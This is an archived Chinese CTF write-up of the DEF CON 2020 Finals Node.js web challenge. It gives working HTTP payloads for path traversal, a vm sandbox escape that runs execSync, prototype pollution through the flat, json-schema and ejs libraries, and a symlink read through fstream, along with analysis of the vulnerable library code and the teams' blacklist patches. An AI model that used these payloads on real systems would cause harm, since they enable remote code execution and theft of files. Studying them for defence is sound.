---
title: Defcon CTF Final Web WriteUp
author: 0day
blog_name: Passer6y's Blog
blog_url: https://0day.design/
source_url: https://0day.design/2020/08/11/defcon%20CTF%20Final%20Web%20WriteUp
published_at: '2020-08-11'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
summary: A salty fish
license: 版权归原作者所有
content_hash: sha256:26e4a243f0e520e326e606eb90d4e8eab5438f6d729915392f72abc30fcfd8eb
---

> **原文标题**：Defcon CTF Final Web WriteUp
> **作者 / 博客**：0day（[Passer6y's Blog](https://0day.design/)）
> **原文链接**：<https://0day.design/2020/08/11/defcon%20CTF%20Final%20Web%20WriteUp>
> **发布日期**：2020-08-11 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# defcon CTF Final Web WriteUp

划水Web选手第一次打defcon，有幸能和`A*0*E`的大佬们一起见证历史，膜!!

比赛分四场，第四场的0点时候才放web题

![-w272](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971224343895.jpg)

源码：<https://github.com/o-o-overflow/dc2020f-nooode-public>

一道nodeJS审计，任意文件包含，需要结合一堆依赖库找利用：

![-w670](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971224343940.jpg)

比赛刚开始的时候可以通过非预期等等姿势来直接包含flag

```http
POST /config/validated/..%2F..%2F..%2F..%2F..%2F..%2F..%2Fflag HTTP/1.1
Host: 10.13.37.1:4017
User-Agent: python-requests/2.22.0
Accept-Encoding: gzip, deflate
Accept: /
Connection: keep-alive
Content-Length: 9

{'foo':1}HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Content-Length: 872
ETag: W/"368-7Bom1uI0U2E3Qp7J9cAwdko+TRk"
Date: Sun, 09 Aug 2020 16:33:58 GMT
Connection: keep-alive

<h1>Invalid or unexpected token</h1>
<h2></h2>
<pre>/flag:1
00059F8A3FCCD27002E4EE7F05C7ED50540869180234D354
^^^^^
```

或者编码一下`/`

```
POST /config/validated/%2fflag/test HTTP/1.1
Host: 10.13.37.1:4017
User-Agent: curl/7.68.0
Accept: */*
```

后来大家修复很多都直接粗暴的把`require`、`readFileSync`的参数都给成常量，然后就没洞打了。

大概到了两点的样子，重置了patch，不能用原来直接写死`require`的方式patch了，白名单patch会被check，最后根据已知poc一个个加的黑名单patch

打node内置库vm沙箱逃逸的payload，在[devdocs.io](https://devdocs.io/node/)可以找到其他内置库

```
POST /config/validated/vm/runInThisContext HTTP/1.1
Host: 10.13.37.1:4017
User-Agent: python-requests/2.22.0
Accept-Encoding: gzip, deflate
Accept: /
Connection: keep-alive
content-type: application/json
Content-Length: 158

["var process = this.constructor.constructor('return this.process')(); process.mainModule.require('child_process').execSync('cat /f'+'l'+'a'+'g').toString()"]
```

预期解有一个应该是用flat的一个原型链污染：<https://github.com/hughsk/flat/issues/105>

```
POST /config/validated/flat/unflatten HTTP/1.1
Host: 10.13.37.1:4017
Connection: keep-alive
Accept-Encoding: gzip, deflate
Accept: /
User-Agent: python-requests/2.24.0
Content-Length: 22
Content-Type: application/x-www-form-urlencoded

__proto__.path=%2Fflag
```

flat是一个js的对象解析库，提供了像下图这样解析对象的功能，当传入`__proto__.path`这样的参数时，即会被污染原型。

![-w917](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413463.jpg)

源码分析：
通过`.`分割参数，将`__proto__`当成key传入即可污染原型

![-w941](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413475.jpg)

![-w329](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413482.jpg)

另外这里还有一个特性即js里可以传入部分参数来进行函数调用，不同于java的多态：

![-w566](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413489.jpg)

修复：
作者在修复中判断了`key1`不能为`__proto__`:

![-w806](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413496.jpg)

还有一个flag会被截断的链

```
POST /config/validated/jsonlint/main HTTP/1.1
Host: 10.13.37.1:4017
User-Agent: python-requests/2.24.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: application/json
Content-Length: 33

{"1":"../../../../../../../flag"}HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Content-Length: 1188
ETag: W/"4a4-a7qhEennNdtDoehPQx3fDgEK7ww"
Date: Sun, 09 Aug 2020 18:26:27 GMT
Connection: keep-alive

<h1>Parse error on line 1:
0002DE946789B7BCFFCC
^
Expecting &#39;STRING&#39;, &#39;NUMBER&#39;, &#39;NULL&#39;, &#39;TRUE&#39;, &#39;FALSE&#39;, &#39;{&#39;, &#39;[&#39;, got &#39;undefined&#39;</h1>
<h2></h2>
<pre>Error: Parse error on line 1:
0002DE946789B7BCFFCC
```

大概5点的样子流量监控到td的大佬软连接读到我们的flag了

```
POST /config/validated/fstream/Writer HTTP/1.1
Host: 127.0.0.1:4017
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:56.0) Gecko/20100101 Firefox/56.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 76
Cookie: __utma=96992031.1308333994.1563790586.1563790586.1563793582.2; csrftoken=jDxu0gfu0oXpRCP5r0wYq0UA7dQau6KfqbXOYH4PQ9O87MwCx5ZAz0THbRMzId2T
Connection: close
Upgrade-Insecure-Requests: 1

{"type":"SymbolicLink","linkpath":"/flag","path":"public/stylesheets/wupco"}
```

这里还可以通过软连接源码去读别人patch绕过。

json-schema的gadget:

```
POST /config/validated HTTP/1.1
Host: 10.13.37.3:4017
User-Agent: python-requests/2.11.1
Accept-Encoding: gzip, deflate
Accept: /
Connection: keep-alive
Content-Length: 90
Content-Type: application/json

{"$schema": {"properties": {"__proto__": {"properties": {"path": {"default": "/flag"}}}}}}
```

调用validate:

![-w991](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413505.jpg)

传入可控的`instance`参数，`schema`为`instance.$schema`传入：

![-w981](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413513.jpg)

这里主要看164行`checkObj`的调用，注意第二个参数`schema.properties`，即为我们post的json数据：

![-w1421](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413533.jpg)

![-w667](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413539.jpg)

checkObj函数的代码如下，将propDef赋值为`objTypeDef.__proto__`，即`schema.properties.__proto__`，然后作为参数再次调用`checkProp(value, schema, path, i)`，而value变成了`instance[i]`即instance的原型`instance.__proto__`：

![-w1466](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413549.jpg)

然后又到了从`checkProp()`执行到了`checkObj()`函数：再一次获取第二个参数`schema.properties`

![-w1085](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413559.jpg)

![-w679](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413572.jpg)

最后将`propDef["default"]`也就是`/flag`，传递给了value，也就是instance的原型，即成功污染：

![-w1421](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413583.jpg)

其他几个链：

```
{"$schema":{"type":"object","properties":{"__proto__":{"type":"object","properties":{"outputFunctionName":{"type":"string","default":"x;var buf = Buffer.alloc(128);var fs = process.mainModule.require(`fs`);var fd=fs.openSync(`/fl`+`ag`);fs.readSync(fd, buf, 0, 128);fs.closeSync(fd);return buf.toString();//x"},"path":{"type":"string","default":"/foo"}}}}}}
```

<https://twitter.com/CVEnew/status/1283502926011543555>

修复代码

```
if(JSON.stringify(req.body).includes('__')) throw new Error('fuck')
if(['vm', 'node-sass', 'jsonlint', 'ejs'].includes(req.params.lib)) throw new Error('asdf')
if(req.params.lib.includes('flag')) throw new Error('asdf')

// pig的修复
for(var Val in Object.prototype)
{
  console.log(Val)
  if(Object.hasOwnProperty(Val)){
    continue
  }else{
    delete Object.prototype[Val];
    console.log(`${Object.prototype[Val]}is delete`);
  }
}
```

因为`~`的原因且出题人没给lock文件导致：服务器可以看到warn漏洞：

![-w845](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413592.jpg)

而本地啥也没有

![-w535](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971465413599.jpg)

几个关键的时间节点：(来自Cody大佬的复盘

![IMG_1488](http://static-passer6y.d0g3.cn/0day/2020-08-11-15971224343948.jpg)
